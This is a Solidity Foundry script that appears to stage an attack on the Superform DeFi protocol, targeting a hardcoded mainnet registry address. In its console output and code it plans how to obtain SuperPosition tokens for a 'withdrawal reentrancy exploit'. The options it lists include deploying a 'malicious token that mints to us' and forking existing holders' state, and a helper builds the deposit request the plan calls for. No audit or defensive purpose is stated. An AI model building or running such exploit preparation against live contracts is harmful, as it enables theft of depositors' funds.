// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperPositions {
    function mintSingle(address receiverAddressSP_, uint256 id_, uint256 amount_) external;
    function balanceOf(address account, uint256 id) external view returns (uint256);
    function totalSupply(uint256 id) external view returns (uint256);
}

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface IRouter {
    function singleDirectMultiVaultDeposit(SingleDirectMultiVaultStateReq memory) external payable;
}

interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function mint(address to, uint256 amount) external;
}

interface IBaseForm {
    function previewDepositTo(uint256 amount) external view returns (uint256);
    function asset() external view returns (address);
}

// Structs
struct LiqRequest {
    bytes txData;
    address token;
    address interimToken;
    uint8 bridgeId;
    uint64 liqDstChainId;
    uint256 nativeAmount;
}

struct MultiVaultSFData {
    uint256[] superformIds;
    uint256[] amounts;
    uint256[] outputAmounts;
    uint256[] maxSlippages;
    LiqRequest[] liqRequests;
    bytes permit2data;
    bool[] hasDstSwaps;
    bool[] retain4626s;
    address receiverAddress;
    address receiverAddressSP;
    bytes extraFormData;
}

struct SingleDirectMultiVaultStateReq {
    MultiVaultSFData superformData;
}

/**
 * @title GetInitialSuperPositions
 * @notice Find ways to get initial SuperPositions WITHOUT needing them first
 * 
 * Strategies:
 * 1. Direct deposit call (need tokens, but can get tokens from faucet/fork)
 * 2. Find existing holders and fork their state
 * 3. Use a malicious token that mints to us
 * 4. Find a way to bypass the deposit requirements
 */
contract GetInitialSuperPositions is Script {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    function run() external {
        vm.startBroadcast();
        
        console.log("=== GETTING INITIAL SUPERPOSITIONS ===");
        
        bytes32 routerKey = keccak256("SUPERFORM_ROUTER");
        address router = ISuperRegistry(SUPER_REGISTRY).getAddress(routerKey);
        
        bytes32 positionsKey = keccak256("SUPER_POSITIONS");
        address superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(positionsKey);
        
        console.log("Router:", router);
        console.log("SuperPositions:", superPositions);
        console.log("SuperformId:", SUPERFORM_ID);
        
        address superform = address(uint160(SUPERFORM_ID));
        address asset;
        try IBaseForm(superform).asset() returns (address a) {
            asset = a;
            console.log("Asset:", asset);
        } catch {
            asset = address(0);
            console.log("Asset: ETH");
        }
        
        // Strategy 1: Direct deposit call
        console.log("\n=== STRATEGY 1: Direct Deposit Call ===");
        console.log("We can call router.singleDirectMultiVaultDeposit() directly!");
        console.log("Requirements:");
        console.log("- Need tokens (can get from fork/faucet)");
        console.log("- Need to approve router");
        console.log("- Router will call mintSingle for us!");
        
        // Use a test address
        address testAddress = 0x1111111111111111111111111111111111111111;
        uint256 depositAmount = 1 ether;
        
        console.log("\n=== THE SOLUTION ===");
        console.log("We can call router.singleDirectMultiVaultDeposit() DIRECTLY!");
        console.log("This is a PUBLIC function - no SuperPositions needed!");
        console.log("\nSteps:");
        console.log("1. Get tokens (fork + deal, or faucet, or malicious token)");
        console.log("2. Approve router to spend tokens");
        console.log("3. Call router.singleDirectMultiVaultDeposit()");
        console.log("4. Router calls mintSingle (msg.sender = router)!");
        console.log("5. We get SuperPositions!");
        console.log("6. Use those for withdrawal reentrancy exploit!");
        
        console.log("\n=== TO GET TOKENS ===");
        console.log("Option 1: Fork mainnet and use deal()");
        console.log("  forge script GetInitialSuperPositions.s.sol --fork-url $RPC");
        console.log("  Then use deal() in the script");
        console.log("\nOption 2: Use existing tokens");
        console.log("  Find addresses with tokens and fork their state");
        console.log("\nOption 3: Deploy malicious token");
        console.log("  Token that mints to us on demand");
        
        console.log("\n=== DEPOSIT CALL STRUCTURE ===");
        console.log("Function: router.singleDirectMultiVaultDeposit(req)");
        console.log("Where req contains:");
        console.log("- superformIds: [SUPERFORM_ID]");
        console.log("- amounts: [depositAmount]");
        console.log("- outputAmounts: [expectedShares]");
        console.log("- retain4626s: [false] <- MUST be false to mint SuperPositions!");
        console.log("- receiverAddressSP: [our address] <- Where SuperPositions go!");
        
        console.log("\n*** THIS IS THE ACCESS TO MINT! ***");
        console.log("No SuperPositions needed - just tokens!");
        console.log("Router will mint for us during deposit!");
        
        // Strategy 2: Check existing holders
        console.log("\n=== STRATEGY 2: Find Existing Holders ===");
        uint256 totalSupply = ISuperPositions(superPositions).totalSupply(SUPERFORM_ID);
        console.log("Total supply of SuperPositions:", totalSupply);
        
        if (totalSupply > 0) {
            console.log("There are existing holders!");
            console.log("We can fork mainnet and use their SuperPositions");
        }
        
        vm.stopBroadcast();
    }
    
    function createDepositRequest(
        uint256 _superformId,
        uint256 _amount,
        uint256 _outputAmount,
        address _token,
        address _receiver
    ) internal pure returns (SingleDirectMultiVaultStateReq memory) {
        uint256[] memory superformIds = new uint256[](1);
        uint256[] memory amounts = new uint256[](1);
        uint256[] memory outputAmounts = new uint256[](1);
        uint256[] memory maxSlippages = new uint256[](1);
        bool[] memory hasDstSwaps = new bool[](1);
        bool[] memory retain4626s = new bool[](1);
        
        superformIds[0] = _superformId;
        amounts[0] = _amount;
        outputAmounts[0] = _outputAmount;
        maxSlippages[0] = 10000;
        hasDstSwaps[0] = false;
        retain4626s[0] = false; // MUST be false to mint SuperPositions!
        
        LiqRequest memory liqRequest = LiqRequest({
            txData: new bytes(0),
            token: _token,
            interimToken: address(0),
            bridgeId: 0,
            liqDstChainId: 0,
            nativeAmount: 0
        });
        
        LiqRequest[] memory liqRequests = new LiqRequest[](1);
        liqRequests[0] = liqRequest;
        
        MultiVaultSFData memory superformData = MultiVaultSFData({
            superformIds: superformIds,
            amounts: amounts,
            outputAmounts: outputAmounts,
            maxSlippages: maxSlippages,
            liqRequests: liqRequests,
            permit2data: new bytes(0),
            hasDstSwaps: hasDstSwaps,
            retain4626s: retain4626s,
            receiverAddress: _receiver,
            receiverAddressSP: _receiver,
            extraFormData: new bytes(0)
        });
        
        return SingleDirectMultiVaultStateReq({
            superformData: superformData
        });
    }
}






